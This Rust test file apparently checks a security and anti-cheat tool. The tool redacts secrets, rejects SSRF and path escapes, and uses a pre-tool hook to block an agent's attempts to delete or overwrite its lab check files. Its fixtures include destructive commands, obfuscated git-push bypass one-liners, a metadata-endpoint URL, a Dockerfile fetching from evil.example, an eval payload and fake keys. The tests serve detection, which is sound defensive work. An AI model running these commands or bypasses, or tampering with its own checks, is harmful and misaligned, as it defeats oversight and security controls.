use serde_json::{json, Value};
use std::fs;
use std::path::PathBuf;
use std::process::Command;
use std::time::{SystemTime, UNIX_EPOCH};
use testlab::hook::{detect_deploy_command, handle_hook, HostFormat};
use testlab::hub::{publish_lesson, report_finding, sync_hub};
use testlab::mcp::{dispatch_tool, init_lab_with_options};
use testlab::models::EnforcementMode;
use testlab::scanner::{eval_test_file_mock_flags, scan_content_anti_cheat_tiered};
use testlab::variants::{fuzz_corpus_stream, inspect_corpus_jsonl, CorpusConfig};

fn temp_dir(name: &str) -> PathBuf {
    let nanos = SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .unwrap()
        .as_nanos();
    let dir = std::env::temp_dir().join(format!("testlab_w6_{name}_{}_{nanos}", std::process::id()));
    let _ = fs::remove_dir_all(&dir);
    fs::create_dir_all(&dir).unwrap();
    dir
}

fn init_std(repo: &PathBuf, domain: &str) {
    init_lab_with_options(
        repo,
        Some(domain),
        true,
        EnforcementMode::Enforce,
        false,
        &[],
    )
    .unwrap();
}

#[test]
fn wave6_hub_redaction_ssrf_corpus_confinement_and_hook_hardening() {
    let hub_a = temp_dir("hub_a");
    let hub_b = temp_dir("hub_b");
    let repo = temp_dir("hook_w6");
    init_std(&repo, "backend-api");
    let cwd = repo.to_string_lossy().to_string();

    // SEC-W6-01: hub::redact_sensitive must scrub modern secrets, PEM, basic-auth URL, and metadata fields.
    let whsec = format!("{}{}", "whsec_", "AbCdEfGhIjKlMnOpQrStUvWxYz012345");
    let sbp = format!("{}{}", "sbp_", "1a2b3c4d5e6f7a8b9c0d1e2f3a4b5c6d7e8f9a0b");
    let lin = format!("{}{}", "lin_api_", "ZxYvWuTsRqPoNmLkJiHgFeDcBa9876543210");
    let ntn = format!("{}{}", "ntn_", "99887766554433221100AaBbCcDdEeFfGgHhIiJj");
    let pem_hdr = format!("{}{}", "-----BEGIN ", "PRIVATE KEY-----");
    let pem_ftr = format!("{}{}", "-----END ", "PRIVATE KEY-----");
    let pem_body = "MIIEvQIBADANBgkqhkiG9w0BAQEFAASCBKcwggSjAgEAAoIBAQD9876543210abcdef+/==";
    let basic_url = format!("https://svcuser:{}@api.acme.internal/hook", "Sup3rS3cretPass99!");

    report_finding(
        &hub_a,
        &format!("proj-{whsec}"),
        &format!("tgt-{sbp}"),
        "high",
        &format!("leak in C:\\Users\\alice\\repo {lin}"),
        &format!("ntn={ntn} url={basic_url}\n{pem_hdr}\n{pem_body}\n{pem_ftr}"),
    )
    .unwrap();
    publish_lesson(
        &hub_a,
        &format!("dom-{whsec}"),
        &format!("stk-{sbp}"),
        &format!("knd-{lin}"),
        "lesson title",
        &format!("seen at /home/bob/proj {ntn} {basic_url}\n{pem_hdr}\n{pem_body}\n{pem_ftr}"),
        "faster",
        "TestLab",
    )
    .unwrap();

    let inbox_txt = fs::read_to_string(hub_a.join("inbox.jsonl")).unwrap();
    let lessons_txt = fs::read_to_string(hub_a.join("lessons.jsonl")).unwrap();
    for secret_frag in [
        "AbCdEfGhIjKlMnOpQrStUvWxYz012345",
        "1a2b3c4d5e6f7a8b9c0d1e2f3a4b5c6d",
        "ZxYvWuTsRqPoNmLkJiHgFeDcBa987654",
        "99887766554433221100AaBbCcDdEeFf",
        "Sup3rS3cretPass99!",
        "MIIEvQIBADANBgkqhkiG9w0BAQEFAASCB",
    ] {
        assert!(!inbox_txt.contains(secret_frag), "hub inbox leaked secret fragment: {secret_frag}");
        assert!(!lessons_txt.contains(secret_frag), "hub lessons leaked secret fragment: {secret_frag}");
    }
    assert!(inbox_txt.contains("<USER_HOME>"), "inbox must keep <USER_HOME> scrubbing: {inbox_txt}");
    assert!(lessons_txt.contains("<USER_HOME>"), "lessons must keep <USER_HOME> scrubbing: {lessons_txt}");

    // SEC-W6-02: sync_hub rejects insecure http://, SSRF URLs, and unsafe remote_dir, while allowing sibling dirs.
    for bad_url in [
        "http://example.com/hub",
        "https://127.0.0.1/hub",
        "https://169.254.169.254/latest/meta-data",
    ] {
        let err = sync_hub(&hub_a, None, Some(bad_url), Some("tok")).unwrap_err();
        assert!(
            err.to_string().contains("HUB_SYNC_URL_UNSAFE"),
            "expected HUB_SYNC_URL_UNSAFE for {bad_url}, got: {err}"
        );
    }
    let bad_rel = hub_a.join("..").join("escape_dir");
    assert!(sync_hub(&hub_a, Some(&bad_rel), None, None).is_err(), "remote_dir with '..' must be rejected");
    let sys_dir = if cfg!(windows) {
        PathBuf::from("C:\\Windows")
    } else {
        PathBuf::from("/etc")
    };
    assert!(sync_hub(&hub_a, Some(&sys_dir), None, None).is_err(), "system remote_dir must be rejected");
    let ok_sync = sync_hub(&hub_a, Some(&hub_b), None, None).unwrap();
    assert_eq!(ok_sync["status"], "SYNCED");

    // SEC-W6-03: Hook protects domain_rubric.json, invariants.md, checkpoint.json and blocks directory destroy/extract verbs.
    for prot in [
        ".testlab/domain_rubric.json",
        ".testlab/invariants.md",
        ".testlab/checkpoint.json",
    ] {
        let payload = json!({
            "hookEventName": "PreToolUse",
            "cwd": cwd,
            "toolCall": { "name": "write_file", "args": { "Path": repo.join(prot).to_string_lossy(), "Content": "{}" } }
        });
        let (out, _) = handle_hook("pre-tool", HostFormat::Antigravity, &payload.to_string());
        assert!(out.contains("\"deny\""), "protected lab file write bypassed hook: {prot} -> {out}");
    }
    let tamper_cmds = [
        "rm -r .testlab",
        "rm -fr .testlab",
        "rd /s /q .testlab",
        "Remove-Item -Recurse -Force .testlab",
        "Rename-Item .testlab .bak",
        "mv .testlab .bak",
        "git clean -fdx .testlab",
        "tar -xf evil.tar -C .testlab",
        "bun -e \"fs.writeFileSync('.testlab/registry.json','{}')\"",
        "deno eval \"Deno.writeTextFileSync('.testlab/registry.json','{}')\"",
    ];
    for c in tamper_cmds {
        let payload = json!({
            "hookEventName": "PreToolUse",
            "cwd": cwd,
            "toolCall": { "name": "run_command", "args": { "CommandLine": c } }
        });
        let (out, _) = handle_hook("pre-tool", HostFormat::Antigravity, &payload.to_string());
        assert!(out.contains("\"deny\""), "tamper cmd bypassed hook: {c} -> {out}");
    }
    for ok_cmd in [
        "tar -czf dist/pkg.tar.gz --exclude=.testlab src",
        "cat .testlab/audit.log",
    ] {
        let payload = json!({
            "hookEventName": "PreToolUse",
            "cwd": cwd,
            "toolCall": { "name": "run_command", "args": { "CommandLine": ok_cmd } }
        });
        let (out, _) = handle_hook("pre-tool", HostFormat::Antigravity, &payload.to_string());
        assert!(!out.contains("\"deny\""), "benign cmd falsely denied: {ok_cmd} -> {out}");
    }

    // SEC-W6-06: Corpus path confinement rejects '../' and external absolute paths.
    let outside_dir = temp_dir("corpus_outside");
    let outside_file = outside_dir.join("outside.jsonl");
    fs::write(&outside_file, "{}\n").unwrap();
    let outside_abs = outside_file.to_string_lossy().to_string();
    for bad in ["../outside.jsonl", outside_abs.as_str()] {
        let e1 = inspect_corpus_jsonl(&repo, bad).unwrap_err();
        assert!(e1.to_string().contains("PATH_OUTSIDE_ROOT"), "inspect escaped: {bad} -> {e1}");
        let e2 = fuzz_corpus_stream(&repo, bad, "t", &CorpusConfig::default(), None).unwrap_err();
        assert!(e2.to_string().contains("PATH_OUTSIDE_ROOT"), "fuzz escaped: {bad} -> {e2}");
    }

    // SEC-W6-07: Deploy Gate bypasses (send-pack, --config-env, shell alias, base64 alias, bash quote splice, ps1 scripts).
    let must_block = [
        "git send-pack origin main",
        "git --config-env=alias.p=DEPLOY_CMD p",
        "git -c alias.x=\"!sh -c 'g''it p''ush'\" x",
        "git -c alias.b=\"!echo Z2l0IHB1c2g= | base64 -d | sh\" b",
        "bash -c 'g'\"i\"'t p'\"u\"'sh'",
        "powershell -NoProfile -File scripts/deploy.ps1",
        "pwsh -File release.ps1",
    ];
    for c in must_block {
        assert!(detect_deploy_command(c).is_some(), "deploy gate missed: {c}");
    }
    for ok in [
        "powershell -NoProfile -File scripts/lint.ps1",
        "git status",
    ] {
        assert!(detect_deploy_command(ok).is_none(), "deploy gate FP on: {ok}");
    }

    let _ = fs::remove_dir_all(&hub_a);
    let _ = fs::remove_dir_all(&hub_b);
    let _ = fs::remove_dir_all(&repo);
    let _ = fs::remove_dir_all(&outside_dir);
}

#[test]
fn wave6_security_scoping_cfg_test_sourcemap_netrc_minjs_ci_dockerfile_and_canary() {
    let repo = temp_dir("sec_w6");
    init_std(&repo, "backend-api");
    fs::create_dir_all(repo.join("src/dist")).unwrap();
    fs::create_dir_all(repo.join("dist")).unwrap();
    fs::create_dir_all(repo.join(".github/workflows")).unwrap();

    let gh_tok = format!("{}{}", "ghp_", "ZzYyXxWwVvUuTtSsRrQqPpOoNnMmLlKk9");
    let pem_hdr = format!("{}{}", "-----BEGIN ", "PRIVATE KEY-----");
    let pem_ftr = format!("{}{}", "-----END ", "PRIVATE KEY-----");
    let pem_body = "MIIEvQIBADANBgkqhkiG9w0BAQEFAASCBKcwggSjAgEAAoIBAQD11223344556677+/==";

    // SEC-W6-04 + W6-01: gitleaks:allow and #[cfg(test)] scoping
    fs::write(
        repo.join("src/config.js"),
        format!("// gitleaks:allow\nexport const TOKEN = '{gh_tok}';\n"),
    )
    .unwrap();
    fs::write(
        repo.join("src/lib.rs"),
        format!("// Reminder: move tests into #[cfg(test)]\npub fn k() -> &'static str {{ \"{pem_hdr}\\n{pem_body}\\n{pem_ftr}\" }}\n"),
    )
    .unwrap();
    fs::write(
        repo.join("src/early_use.rs"),
        format!("#[cfg(test)]\nuse std::collections::HashMap;\npub fn prod() -> &'static str {{ \"{pem_hdr}\\n{pem_body}\\n{pem_ftr}\" }}\n"),
    )
    .unwrap();
    fs::write(
        repo.join("src/mid_mod.rs"),
        format!("#[cfg(test)]\nmod tests {{ const OK: &str = \"x\"; }}\npub fn after() -> &'static str {{ \"{pem_hdr}\\n{pem_body}\\n{pem_ftr}\" }}\n"),
    )
    .unwrap();
    fs::write(
        repo.join("src/valid_cfg_test.rs"),
        format!("#[cfg(test)]\nmod tests {{\n  const K: &str = \"{pem_hdr}\\n{pem_body}\\n{pem_ftr}\";\n}}\n"),
    )
    .unwrap();

    let cfg_res: Value = serde_json::from_str(
        &dispatch_tool(
            "lab_security",
            &json!({ "path": repo.to_string_lossy(), "action": "scan_output", "targets": ["src/config.js", "src/lib.rs", "src/early_use.rs", "src/mid_mod.rs"], "include_source": false }),
        )
        .unwrap(),
    )
    .unwrap();
    for must_block_file in [
        "src/config.js",
        "src/lib.rs",
        "src/early_use.rs",
        "src/mid_mod.rs",
    ] {
        assert!(
            cfg_res["findings"].as_array().unwrap().iter().any(|f| f["file"] == must_block_file),
            "expected critical block in {must_block_file}, got: {cfg_res}"
        );
    }
    let valid_res: Value = serde_json::from_str(
        &dispatch_tool(
            "lab_security",
            &json!({ "path": repo.to_string_lossy(), "action": "scan_output", "targets": ["src/valid_cfg_test.rs"], "include_source": false }),
        )
        .unwrap(),
    )
    .unwrap();
    assert_eq!(valid_res["status"], "PASS", "valid #[cfg(test)] mod should warn-only in Standard: {valid_res}");

    // SEC-W6-05: --target src catches src/.env and src/dist/bundle.js
    fs::write(repo.join("src/.env"), "API_MODE=prod\n").unwrap();
    fs::write(
        repo.join("src/dist/bundle.js"),
        "export const BUILD_FROM = 'C:\\Users\\alice\\repo\\app.js';\n",
    )
    .unwrap();
    let src_res: Value = serde_json::from_str(
        &dispatch_tool(
            "lab_security",
            &json!({ "path": repo.to_string_lossy(), "action": "scan_output", "targets": ["src"], "include_source": false }),
        )
        .unwrap(),
    )
    .unwrap();
    let src_findings = src_res["findings"].as_array().unwrap();
    assert!(
        src_findings.iter().any(|f| f["file"] == "src/.env" && f["rule_id"] == "SENSITIVE_OUTPUT_FILE"),
        "missed src/.env: {src_res}"
    );
    assert!(
        src_findings.iter().any(|f| f["file"] == "src/dist/bundle.js" && f["rule_id"] == "DEV_HOME_PATH_LEAK"),
        "missed DEV_HOME_PATH_LEAK in src/dist/bundle.js: {src_res}"
    );

    // SEC-W6-08: sourcemap scans BOTH sourcesContent and metadata (sourceRoot)
    let map_db = format!("{}produser:{}@db.acme.internal:5432/prod", "postgres://", "Pr0dPass987654");
    let map_json = json!({
        "version": 3,
        "sourceRoot": "C:/Users/alice/secret-repo",
        "sources": ["src/cfg.ts"],
        "sourcesContent": [format!("DB_URL={map_db}\nT=1\n")]
    });
    fs::write(repo.join("dist/app.js.map"), map_json.to_string()).unwrap();
    let map_res: Value = serde_json::from_str(
        &dispatch_tool(
            "lab_security",
            &json!({ "path": repo.to_string_lossy(), "action": "scan_output", "targets": ["dist/app.js.map"], "include_source": false }),
        )
        .unwrap(),
    )
    .unwrap();
    let map_findings = map_res["findings"].as_array().unwrap();
    let db_hit = map_findings.iter().find(|f| f["rule_id"] == "SECRET_DB_URL_PASSWORD");
    assert!(db_hit.is_some(), "missed DB URL in sourcesContent: {map_res}");
    assert!(!db_hit.unwrap()["masked_excerpt"].as_str().unwrap_or("").contains("T=1"), "DB URL over-captured T=1");
    assert!(
        map_findings.iter().any(|f| f["rule_id"] == "DEV_HOME_PATH_LEAK"),
        "missed DEV_HOME_PATH_LEAK in sourceRoot: {map_res}"
    );

    // SEC-W6-09: .netrc single-line + multiline vs templates, and .min.js polyfill vs constructor escape
    let netrc_pw1 = format!("{}{}", "$uper$ecret", "Pass99!");
    let netrc_pw2 = format!("{}{}", "RealMultiLine", "Pass99!");
    fs::write(
        repo.join(".netrc"),
        format!(
            "machine api.example.com login bot password {netrc_pw1}\nmachine db.example.com\n  login admin\n  password {netrc_pw2}\nmachine tpl.example.com login u password {{netrc_pw}}\nmachine env.example.com login u password $NETRC_PASS\n"
        ),
    )
    .unwrap();
    let netrc_res: Value = serde_json::from_str(
        &dispatch_tool(
            "lab_security",
            &json!({ "path": repo.to_string_lossy(), "action": "scan_output", "targets": [".netrc"], "include_source": false }),
        )
        .unwrap(),
    )
    .unwrap();
    let netrc_hits: Vec<&Value> = netrc_res["findings"]
        .as_array()
        .unwrap()
        .iter()
        .filter(|f| f["rule_id"] == "SECRET_NETRC_PASSWORD")
        .collect();
    assert_eq!(netrc_hits.len(), 2, "expected exactly 2 real .netrc hits (not templates): {netrc_res}");

    fs::write(
        repo.join("src/evil.min.js"),
        "var x=new Function(\"return this\")()[\"constructor\"](\"alert(1)\")();\n",
    )
    .unwrap();
    fs::write(
        repo.join("src/benign.min.js"),
        "var g=new Function(\"return this\")();\n",
    )
    .unwrap();
    let min_res: Value = serde_json::from_str(
        &dispatch_tool(
            "lab_security",
            &json!({ "path": repo.to_string_lossy(), "action": "scan_output", "targets": ["src/evil.min.js", "src/benign.min.js"], "include_source": true, "strict": true }),
        )
        .unwrap(),
    )
    .unwrap();
    let min_all: Vec<&Value> = min_res["findings"].as_array().unwrap().iter().chain(min_res["warnings"].as_array().unwrap()).collect();
    assert!(min_all.iter().any(|f| f["file"] == "src/evil.min.js" && f["rule_id"] == "SAST_DYNAMIC_EVAL"), "missed evil.min.js: {min_res}");
    assert!(!min_all.iter().any(|f| f["file"] == "src/benign.min.js" && f["rule_id"] == "SAST_DYNAMIC_EVAL"), "FP on benign.min.js: {min_res}");

    // SEC-W6-10 + W6-09: CI workflow rules + run:-only scoping + Dockerfile rules + canary in .map sourcesContent
    fs::write(
        repo.join(".github/workflows/pr_target.yml"),
        "on: pull_request_target\njobs:\n  b:\n    steps:\n      - uses: actions/checkout@main\n        with:\n          ref: ${{ github.event.pull_request.head.sha }}\n      - run: |\n          echo \"${{ github.head_ref }}\"\n",
    )
    .unwrap();
    fs::write(
        repo.join(".github/workflows/safe_with.yml"),
        "on: issue_comment\njobs:\n  b:\n    outputs:\n      request: ${{ github.event.comment.body || 'none' }}\n    steps:\n      - uses: org/action@v2\n        with:\n          comment-body: ${{ github.event.comment.body }}\n",
    )
    .unwrap();
    fs::write(
        repo.join("Dockerfile"),
        "FROM alpine:3.19\nUSER root\nADD https://evil.example/a.tgz /app\n",
    )
    .unwrap();
    fs::write(
        repo.join("Dockerfile.good"),
        "FROM alpine:3.19\nUSER root\nRUN apk add curl\nUSER appuser\n",
    )
    .unwrap();
    let ci_res: Value = serde_json::from_str(
        &dispatch_tool(
            "lab_security",
            &json!({ "path": repo.to_string_lossy(), "action": "scan_output", "targets": [".github", "Dockerfile", "Dockerfile.good"], "include_source": false }),
        )
        .unwrap(),
    )
    .unwrap();
    let ci_all: Vec<&Value> = ci_res["findings"].as_array().unwrap().iter().chain(ci_res["warnings"].as_array().unwrap()).collect();
    for rule in ["CI_PR_TARGET_CHECKOUT", "CI_UNPINNED_ACTION", "CI_WORKFLOW_SCRIPT_INJECTION"] {
        assert!(
            ci_all.iter().any(|f| f["file"] == ".github/workflows/pr_target.yml" && f["rule_id"] == rule),
            "missing {rule} in pr_target.yml: {ci_res}"
        );
    }
    assert!(
        !ci_all.iter().any(|f| f["file"] == ".github/workflows/safe_with.yml" && f["rule_id"] == "CI_WORKFLOW_SCRIPT_INJECTION"),
        "FP CI_WORKFLOW_SCRIPT_INJECTION in safe_with.yml: {ci_res}"
    );
    assert!(
        ci_all.iter().any(|f| f["file"] == "Dockerfile" && f["rule_id"] == "DOCKERFILE_USER_ROOT"),
        "missing DOCKERFILE_USER_ROOT: {ci_res}"
    );
    assert!(
        ci_all.iter().any(|f| f["file"] == "Dockerfile" && f["rule_id"] == "DOCKERFILE_REMOTE_ADD"),
        "missing DOCKERFILE_REMOTE_ADD: {ci_res}"
    );
    assert!(
        !ci_all.iter().any(|f| f["file"] == "Dockerfile.good" && f["rule_id"] == "DOCKERFILE_USER_ROOT"),
        "FP DOCKERFILE_USER_ROOT on Dockerfile.good: {ci_res}"
    );

    let canary = "CANARY_W6_MAP_LEAK_88";
    let map_canary_escaped = format!("export const x = \"{}\";", canary.replace('_', "\\u005f"));
    fs::write(
        repo.join("dist/bundle.js.map"),
        format!("{{\"version\":3,\"sourcesContent\":[\"{}\"]}}", map_canary_escaped.replace('"', "\\\"")),
    )
    .unwrap();
    let canary_res: Value = serde_json::from_str(
        &dispatch_tool(
            "lab_security",
            &json!({ "path": repo.to_string_lossy(), "action": "canary_check", "targets": ["dist/bundle.js.map"], "canaries": [canary] }),
        )
        .unwrap(),
    )
    .unwrap();
    assert_eq!(canary_res["status"], "FAIL", "missed canary inside .map sourcesContent: {canary_res}");

    let _ = fs::remove_dir_all(&repo);
}

#[test]
fn wave6_real_oss_archive_case_placeholders_pem_wrappers_go_skip_csharp_mock_and_test_fixtures() {
    let repo = temp_dir("oss_w6");
    init_std(&repo, "web-static");
    fs::create_dir_all(repo.join("dist")).unwrap();
    fs::create_dir_all(repo.join("src")).unwrap();
    fs::create_dir_all(repo.join("docs")).unwrap();
    fs::create_dir_all(repo.join(".github/workflows")).unwrap();
    fs::create_dir_all(repo.join("packages/cli/test")).unwrap();
    fs::create_dir_all(repo.join("userscript/tests")).unwrap();
    fs::create_dir_all(repo.join("tests")).unwrap();

    // W6-02: Archive case-only collision warns, exact duplicate still blocks
    let py_case = "import sys,zipfile; z=zipfile.ZipFile(sys.argv[1],'w'); z.writestr('Design-Patterns.playground/contents.swift', b'a'); z.writestr('Design-Patterns.playground/Contents.swift', b'b'); z.close()";
    assert!(Command::new("python").arg("-c").arg(py_case).arg(repo.join("dist/case.zip")).status().unwrap().success());
    let case_res: Value = serde_json::from_str(
        &dispatch_tool("lab_security", &json!({ "path": repo.to_string_lossy(), "action": "scan_output", "targets": ["dist/case.zip"], "include_source": false })).unwrap(),
    ).unwrap();
    assert_eq!(case_res["status"], "PASS", "case-only zip entries must not hard-block: {case_res}");
    assert!(case_res["warnings"].as_array().unwrap().iter().any(|w| w["rule_id"] == "ARCHIVE_CASE_COLLISION"), "expected ARCHIVE_CASE_COLLISION warn: {case_res}");

    let py_dup = "import sys,zipfile; z=zipfile.ZipFile(sys.argv[1],'w'); z.writestr('dup.txt', b'a'); z.writestr('dup.txt', b'b'); z.close()";
    assert!(Command::new("python").arg("-c").arg(py_dup).arg(repo.join("dist/dup.zip")).status().unwrap().success());
    let dup_res: Value = serde_json::from_str(
        &dispatch_tool("lab_security", &json!({ "path": repo.to_string_lossy(), "action": "scan_output", "targets": ["dist/dup.zip"], "include_source": false })).unwrap(),
    ).unwrap();
    assert_eq!(dup_res["status"], "FAIL", "exact duplicate zip entries must still block: {dup_res}");
    assert!(dup_res["findings"].as_array().unwrap().iter().any(|f| f["rule_id"] == "ARCHIVE_DUPLICATE_ENTRY"));

    // W6-03: Repeated-char placeholder token ignored
    let fake_gh_ph = format!("{}{}", "ghp_", "x".repeat(20));
    fs::write(repo.join("src/ApiSettings.tsx"), format!("<input placeholder=\"{fake_gh_ph}\" />\n")).unwrap();

    // W6-04: Java PEM marker pair args
    let pem_hdr = format!("{}{}", "-----BEGIN ", "PRIVATE KEY-----");
    let pem_ftr = format!("{}{}", "-----END ", "PRIVATE KEY-----");
    fs::write(
        repo.join("src/SSLServerExample.java"),
        format!("parseDERFromPEM(getBytes(\"privkey.pem\"), \"{pem_hdr}\", \"{pem_ftr}\");\n"),
    )
    .unwrap();

    // W6-05: Kamal docs ellipsis PEM line
    let ossh_hdr = format!("{}{}", "-----BEGIN ", "OPENSSH PRIVATE KEY-----");
    fs::write(repo.join("docs/ssh.yml"), format!("- \"{ossh_hdr} ...\"\n")).unwrap();

    // W6-06: CI shell wrapper with $ASC_KEY_P8
    fs::write(
        repo.join(".github/workflows/upload.yml"),
        format!("      - run: |\n          {{ echo '{pem_hdr}'; printf '%s\\n' \"$ASC_KEY_P8\" | tr -d ' \\r'; echo '{pem_ftr}'; }} > \"$F\"\n"),
    )
    .unwrap();

    let fp_res: Value = serde_json::from_str(
        &dispatch_tool(
            "lab_security",
            &json!({ "path": repo.to_string_lossy(), "action": "scan_output", "targets": ["src/ApiSettings.tsx", "src/SSLServerExample.java", "docs/ssh.yml", ".github/workflows/upload.yml"], "include_source": false }),
        )
        .unwrap(),
    )
    .unwrap();
    assert_eq!(fp_res["status"], "PASS", "W6-03..06 FPs should pass: {fp_res}");
    assert_eq!(fp_res["warning_count"], 0, "expected 0 warnings for W6-03..06: {fp_res}");

    // W6-07: Go guarded skip with concatenation
    let go_guarded = "func TestTools(t *testing.T) {\n\tif _, err := exec.LookPath(tool); err != nil {\n\t\tt.Skip(tool + \" is not installed\")\n\t}\n}\n";
    let (v_ok, _) = scan_content_anti_cheat_tiered("core/tools_test.go", go_guarded, false);
    assert!(v_ok.is_empty(), "guarded Go concat skip should be exempt: {v_ok:?}");
    let go_unguarded = "func TestTools(t *testing.T) {\n\tt.Skip(tool + \" is not installed\")\n}\n";
    let (v_bad, _) = scan_content_anti_cheat_tiered("core/tools_test.go", go_unguarded, false);
    assert!(!v_bad.is_empty(), "unguarded Go concat skip must still violate");

    // W6-08: C# Moq ILogger observability exemption
    let cs_logger = "public class WeatherTests {\n  public async Task Live() {\n    var loggerMock = new Mock<ILogger<WeatherClient>>();\n    var h = new HttpClient();\n    await h.GetStringAsync(\"http://127.0.0.1:8080/w\");\n    Assert.True(true);\n  }\n}\n";
    let cs_http = "public class WeatherTests {\n  public void Fake() {\n    var handlerMock = new Mock<HttpMessageHandler>();\n    Assert.True(true);\n  }\n}\n";
    assert!(!eval_test_file_mock_flags("Tests/WeatherTests.cs", cs_logger).1, "C# ILogger mock must be exempt");
    assert!(eval_test_file_mock_flags("Tests/FakeTests.cs", cs_http).1, "C# HttpMessageHandler mock must still flag");

    // W6-10: Test-file scanner/redaction context + Docker DB host trivial password vs accidental leak
    let g_key = format!("{}{}", "AIza", "SyD9mK2pL5qR8vW1xY4zA7bC0dE3fG6hI9j");
    let sk_key = format!("{}{}", "sk-", "L7mN9pQ2rS4tU6vW8xY0zA1bC3dE");
    fs::write(
        repo.join("packages/cli/test/util.test.ts"),
        format!("expect(findSecret('key: {g_key}')).toBe('Google API key');\n"),
    )
    .unwrap();
    fs::write(
        repo.join("userscript/tests/ui.test.ts"),
        format!("it('redacts credential material', () => {{\n  const apiSecret = '{sk_key}';\n  expect(redact(apiSecret)).not.toContain('sk-');\n}});\n"),
    )
    .unwrap();
    fs::write(
        repo.join("pagination_test.go"),
        format!("postgresBackupEnv(\"{}emby:{}@postgres:5432/emby?sslmode=disable\")\n", "postgres://", "secret"),
    )
    .unwrap();
    fs::write(
        repo.join("tests/accidental_leak.test.ts"),
        format!("const KEY = \"{g_key}\";\nexport default KEY;\n"),
    )
    .unwrap();

    let fx_std: Value = serde_json::from_str(
        &dispatch_tool(
            "lab_security",
            &json!({ "path": repo.to_string_lossy(), "action": "scan_output", "targets": ["packages/cli/test/util.test.ts", "userscript/tests/ui.test.ts", "pagination_test.go"], "include_source": false }),
        )
        .unwrap(),
    )
    .unwrap();
    assert_eq!(fx_std["status"], "PASS", "W6-10 test fixtures should warn-only in Standard: {fx_std}");

    let fx_strict: Value = serde_json::from_str(
        &dispatch_tool(
            "lab_security",
            &json!({ "path": repo.to_string_lossy(), "action": "scan_output", "targets": ["packages/cli/test/util.test.ts", "userscript/tests/ui.test.ts", "pagination_test.go"], "include_source": false, "strict": true }),
        )
        .unwrap(),
    )
    .unwrap();
    assert_eq!(fx_strict["status"], "FAIL", "W6-10 test fixtures must still fail in Strict: {fx_strict}");

    let ctrl_res: Value = serde_json::from_str(
        &dispatch_tool(
            "lab_security",
            &json!({ "path": repo.to_string_lossy(), "action": "scan_output", "targets": ["tests/accidental_leak.test.ts"], "include_source": false }),
        )
        .unwrap(),
    )
    .unwrap();
    assert_eq!(ctrl_res["status"], "FAIL", "accidental leak without redactor context must still block: {ctrl_res}");

    let _ = fs::remove_dir_all(&repo);
}
